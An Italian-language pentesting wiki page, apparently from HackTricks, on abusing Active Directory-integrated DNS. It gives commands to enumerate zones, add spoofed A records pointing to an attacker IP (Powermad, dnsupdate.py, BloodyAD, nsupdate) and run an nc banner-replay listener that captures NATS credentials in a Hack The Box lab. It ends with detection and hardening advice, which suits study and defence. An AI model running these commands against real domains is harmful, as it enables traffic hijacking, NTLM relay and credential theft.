# <span class="translation-source-anchor" id="ad-dns-records"></span>Record DNS di AD

{{#include ../../banners/hacktricks-training.md}}

Per impostazione predefinita, **qualsiasi utente** in Active Directory può **enumerare tutti i record DNS** nelle zone DNS del dominio o della foresta, in modo simile a un trasferimento di zona (gli utenti possono elencare gli oggetti figlio di una zona DNS in un ambiente AD).

Lo strumento [**adidnsdump**](https://github.com/dirkjanm/adidnsdump) consente l'**enumerazione** e l'**esportazione** di **tutti i record DNS** della zona a fini di ricognizione delle reti interne.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0 (aprile 2025) aggiunge l'output JSON/Greppable (`--json`), la risoluzione DNS multithread e il supporto per TLS 1.2/1.3 durante la connessione a LDAPS  

Per ulteriori informazioni, leggi [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>Creazione / modifica dei record (spoofing ADIDNS)

Poiché il gruppo **Authenticated Users** dispone per impostazione predefinita dell'autorizzazione **Create Child** nell'ACL discrezionale (DACL) della zona, qualsiasi account di dominio (o account computer) può registrare record aggiuntivi. Questo può essere sfruttato per dirottare il traffico, forzare un relay NTLM o persino compromettere completamente il dominio.

### PowerMad / Invoke-DNSUpdate (PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py (Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(dnsupdate.py è incluso in Impacket ≥0.12.0)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>Primitive di attacco comuni

1. **Record wildcard** – `*.<zone>` trasforma il server DNS di AD in un sistema di risposta esteso a tutta l'organizzazione, simile allo spoofing LLMNR/NBNS. Può essere sfruttato per acquisire hash NTLM o inoltrarli tramite relay a LDAP/SMB. (È necessario disabilitare la ricerca WINS.)<sup>[[1]](#references)</sup>    
2. **Dirottamento WPAD** – aggiungere `wpad` (oppure un record **NS** che punta a un host dell'attaccante per aggirare la Global-Query-Block-List) e inoltrare in modo trasparente le richieste HTTP in uscita tramite un proxy, per raccogliere credenziali. Microsoft ha corretto gli aggiramenti tramite wildcard/DNAME (CVE-2018-8320), ma i **record NS funzionano ancora**.<sup>[[1]](#references)</sup>    
3. **Acquisizione di una voce obsoleta** – rivendicando l'indirizzo IP appartenuto in precedenza a una workstation, la voce DNS associata continuerà a essere risolta, consentendo attacchi di delega vincolata basata sulle risorse o Shadow Credentials senza intervenire affatto sul DNS.    
4. **Spoofing DHCP → DNS** – in una configurazione Windows DHCP+DNS predefinita, un attaccante non autenticato sulla stessa subnet può sovrascrivere qualsiasi record A esistente (inclusi quelli dei controller di dominio) inviando richieste DHCP contraffatte che attivano aggiornamenti DNS dinamici (Akamai “DDSpoof”, 2023).  Questo consente un attacco machine-in-the-middle su Kerberos/LDAP e può portare alla completa compromissione del dominio.<sup>[[2]](#references)</sup>    
5. **Certifried (CVE-2022-26923)** – modificare il valore di `dNSHostName` di un account computer sotto il proprio controllo, registrare un record A corrispondente e quindi richiedere un certificato per quel nome per impersonare il controller di dominio. Strumenti come **Certipy** o **BloodyAD** automatizzano completamente la procedura.  

Un record DNS di AD con [informazioni di destinazione serializzate](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073) può far parte di una catena di relay condizionale: chi effettua la chiamata deve disporre dei diritti per creare record, di un percorso di coercizione che induca il computer di destinazione ad autenticarsi con quel nome e di una destinazione di relay che accetti l'autenticazione risultante. Valuta separatamente il protocollo di destinazione; la firma SMB sulla connessione in ingresso non determina, da sola, se una destinazione HTTPS WinRM accetti il relay. Il livello delle patch, la gestione dei nomi, l'Extended Protection e la configurazione del servizio possono cambiare l'esito.

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>Dirottamento di servizi interni tramite record dinamici obsoleti (caso di studio NATS)

Quando gli aggiornamenti dinamici sono aperti a tutti gli utenti autenticati, **il nome di un servizio deregistrato può essere registrato nuovamente e indirizzato verso un'infrastruttura controllata dall'attaccante**. Il controller di dominio Mirage HTB ha esposto il nome host `nats-svc.mirage.htb` dopo la pulizia DNS, quindi qualsiasi utente con privilegi limitati poteva:<sup>[[3]](#references)</sup>

1. **Verificare che il record sia assente** e individuare il SOA con `dig`:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **Ricreare il record** puntandolo a un'interfaccia esterna/VPN sotto il proprio controllo:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **Impersonare il servizio in chiaro**. I client NATS si aspettano di ricevere un banner `INFO { ... }` prima di inviare le credenziali, quindi basta copiare un banner legittimo dal broker reale per sottrarre i segreti:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

Qualsiasi client che risolve il nome dirottato invierà immediatamente al listener il proprio frame JSON `CONNECT` (inclusi `"user"`/`"pass"`). Eseguire il binario ufficiale `nats-server -V` sull'host dell'attaccante, disabilitarne la redazione dei log o semplicemente intercettare la sessione con Wireshark permette di ottenere le stesse credenziali in chiaro, perché TLS era opzionale.

4. **Sfruttare le credenziali acquisite per spostarsi lateralmente** – in Mirage, l'account NATS sottratto forniva accesso a JetStream, che esponeva eventi di autenticazione storici contenenti nomi utente e password AD riutilizzabili.

Questo schema si applica a ogni servizio integrato con AD che si basa su handshake TCP non protetti (API HTTP, RPC, MQTT ecc.): una volta dirottato il record DNS, l'attaccante diventa il servizio.
Per l'enumerazione lato broker e il flusso di lavoro relativo ai messaggi conservati, vedere [Penetration test NATS / JetStream](../../network-services-pentesting/4222-pentesting-nats.md).

---

## <span class="translation-source-anchor" id="detection--hardening"></span>Rilevamento e rafforzamento della sicurezza

* Negare a **Authenticated Users** il diritto *Create all child objects* nelle zone sensibili e delegare gli aggiornamenti dinamici a un account dedicato utilizzato da DHCP.
* Se gli aggiornamenti dinamici sono necessari, impostare la zona su **Solo protetti** e abilitare **Protezione dei nomi** in DHCP, in modo che solo l'oggetto computer proprietario possa sovrascrivere il proprio record.
* Monitorare gli ID evento 257/252 (aggiornamento dinamico) e 770 (trasferimento di zona) del server DNS, nonché le scritture LDAP in `CN=MicrosoftDNS,DC=DomainDnsZones`.
* Bloccare i nomi pericolosi (`wpad`, `isatap`, `*`) con un record intenzionalmente innocuo o tramite la Global Query Block List.
* Mantenere aggiornati i server DNS: ad esempio, le vulnerabilità RCE CVE-2024-26224 e CVE-2024-26231 hanno raggiunto **CVSS 9.8** e sono sfruttabili da remoto contro i controller di dominio.  



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [ADIDNS rivisitato - WPAD, GQBL e altro](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018, ancora oggi il riferimento de facto per gli attacchi wildcard/WPAD)
- [2] [Spoofing dei record DNS sfruttando gli aggiornamenti dinamici DNS di DHCP](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (dicembre 2023)
- [3] [HackTheBox Mirage: concatenare fughe di dati NFS, abuso del DNS dinamico, furto di credenziali NATS, segreti JetStream e Kerberoasting](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [Entrare nella zona: scaricare il DNS di Active Directory usando adidnsdump](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
